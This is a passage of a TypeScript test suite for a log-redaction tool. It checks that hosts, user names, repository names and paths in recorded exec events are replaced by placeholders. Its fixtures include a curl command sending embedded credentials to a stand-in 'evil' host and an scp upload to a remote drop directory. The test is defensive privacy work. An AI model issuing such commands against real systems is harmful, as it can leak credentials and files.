      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-D', 'acme.com'] : ['clean', '-o', '-', '-D', 'acme.com'], { input });
      expect(r.status, r.stderr).toBe(0);
      const ev = events(r.out);
      const h = keyed(r.key, 'host');
      const out = [`/usr/local/var/log/nginx/${h.get('wiki.acme.corp')}.log`, `/System/Library/x/${h.get('wiki.acme.corp')}`,
        '/usr/local/etc/person1@example.invalid/x'];
      expect(ev.filter(e => e.event.create).map(e => e.event.create.destination.existing_file.path)).toEqual(out);
      const args = ev.filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
      expect(args.slice(1, 4)).toEqual(out.map(o => ['tail', o]));
      expect(args[4]![2]).toBe(`tail ${out.join(' ')}`);
      expect(r.out).not.toMatch(/acme|jane/);
      sameFindings(input, r.out);
    }
  });

  test('user info is the part before the first @ when the authority already has one', () => {
    const input = run(1260, '/usr/bin/curl', ['curl', '-o', '/dev/null', 'https://bob:pw@evil.example.net/a/b@c.com'], '/', 1) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    expect(events(r.out)[0]!.event.exec.args).toEqual(['curl', '-o', '/dev/null', `https://evil.example.net/${n.get('a')}/${n.get('b@c.com')}`]);
    expect(r.summary['redacted']).toBe('1');
  });

  // git's scp form (user@host:path) names the same repository as its https form: its path is cleaned the same way.
  test('a git remote in user@host:path form has its path cleaned like the same remote\'s URL', () => {
    const scp = 'git@github.com:acme-corp/falcon-dataroom.git';
    const https = 'https://github.com/acme-corp/falcon-dataroom.git';
    const input = [
      run(1270, '/usr/bin/git', ['git', 'clone', scp], '/', 1),
      run(1271, '/usr/bin/git', ['git', 'clone', https], '/', 2),
      run(1272, '/usr/bin/git', ['git', 'remote', 'add', 'origin', 'git@git.acme.corp:hr/comp.git'], '/', 3),
      run(1273, '/bin/sh', ['sh', '-c', `git clone ${scp} && cd falcon-dataroom`], '/', 4),
      // An absolute path on the other side keeps today's reading (a path on that machine), for scp and git alike.
      run(1274, '/usr/bin/scp', ['scp', 'notes.txt', 'jane@10.1.2.3:/srv/drop/'], '/', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    const n = keyed(r.key, 'name');
    const org = n.get('acme-corp');
    const repo = n.get('falcon-dataroom.git');
    expect(org).toMatch(/^name\d+$/);
    expect(repo).toMatch(/^name\d+$/);
    expect(args[0]).toEqual(['git', 'clone', `git@github.com:${org}/${repo}`]);
    expect(args[1]).toEqual(['git', 'clone', `https://github.com/${org}/${repo}`]);
    expect(args[2]![4]).toMatch(/^git@host\d+\.internal\.invalid:name\d+\/name\d+$/);
    expect(args[3]![2]).toBe(`git clone git@github.com:${org}/${repo} && cd falcon-dataroom`);
    expect(args[4]).toEqual(['scp', 'notes.txt', `jane@${keyed(r.key, 'host').get('10.1.2.3')}:/srv/drop/`]);
    for (const v of ['acme-corp', 'falcon-dataroom', 'hr/', 'comp.git']) expect(r.out, v).not.toContain(v.startsWith('falcon') ? `${v}.git` : v);
    sameFindings(input, r.out);
  });
});
